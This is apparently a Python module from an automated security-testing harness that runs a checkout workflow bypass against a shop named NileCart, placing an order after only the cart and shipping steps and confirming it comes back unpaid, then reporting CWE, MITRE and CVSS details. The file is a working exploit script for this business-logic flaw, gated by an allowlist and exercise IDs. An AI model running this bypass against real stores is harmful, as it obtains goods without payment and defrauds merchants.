"""Live chain: checkout workflow bypass on NileCart (R-WEB / business logic, CWE-841).

A correct checkout completes cart -> shipping -> payment before an order can be placed. NileCart's
/api/checkout/place does not enforce that the payment step happened, so the agent skips payment and
still receives a confirmed order. The state-diff oracle proves it: the placed order comes back
status=confirmed with paid=false, i.e. goods confirmed without payment.
"""
from __future__ import annotations

import json
import sys
import uuid

import httpx

from .allowlist import Allowlist
from .findings import Finding, Step
from .transport import Transport


def run_workflow_chain(base_url: str, exercise_run_id: str | None = None,
                       allowlist: Allowlist | None = None,
                       client: httpx.Client | None = None) -> Finding:
    allowlist = allowlist or Allowlist.default()
    run_id = exercise_run_id or f"EXR-20261225-{uuid.uuid4().hex[:4].upper()}"
    tx = Transport(allowlist=allowlist, exercise_run_id=run_id)
    sid = "WFBYPASS" + uuid.uuid4().hex[:4]
    steps: list[Step] = []
    owns = client is None
    client = client or httpx.Client(base_url=base_url, timeout=10.0)
    try:
        # Step 1 — advance only cart + shipping, deliberately skipping the payment step.
        for st in ("cart", "shipping"):
            tx.request("POST", f"{base_url}/api/checkout/step", client=client,
                       headers={"X-Session": sid}, json={"step": st})
        # Step 2 — place the order; a correct flow would reject this (payment missing).
        placed = tx.request("POST", f"{base_url}/api/checkout/place", client=client,
                            headers={"X-Session": sid}, json={})
        body = placed.json() if placed.headers.get("content-type", "").startswith("application/json") else {}
        # Oracle: order confirmed AND not paid AND payment step absent from completed steps.
        bypassed = (body.get("status") == "confirmed" and body.get("paid") is False
                    and "payment" not in body.get("completed_steps", []))
        steps.append(Step(
            step=1, action="checkout_workflow_bypass", cwe_id="CWE-841", verified=bypassed,
            oracle="state_diff",
            evidence=(f"order {body.get('order_id')} confirmed with paid={body.get('paid')} after "
                      f"completing {body.get('completed_steps')} (payment skipped)")
            if bypassed else f"order not placed without payment (status={body.get('status')})",
            request={"method": "POST", "url": f"{base_url}/api/checkout/place",
                     "body": '{"skip": "payment"}'},
            mitre_technique_id="T1565", state_carried=["session"]))
    finally:
        if owns:
            client.close()

    return Finding(
        target_asset="AST-WEB-SHOP",
        exercise_run_id=run_id,
        title="NileCart checkout workflow bypass (order confirmed without payment)",
        domain="business_logic",
        cwe_id="CWE-841",
        stride_category="Tampering",
        mitre_technique_id="T1565",
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N",
        cvss_score=7.5,
        steps=steps,
    )


def main(argv: list[str]) -> int:
    if not argv:
        print(__doc__)
        return 2
    finding = run_workflow_chain(argv[0].rstrip("/"), argv[1] if len(argv) > 1 else None)
    print(json.dumps(finding.to_payload(), indent=2))
    print(f"\nexploit_status = {finding.exploit_status}", file=sys.stderr)
    return 0 if finding.verified else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
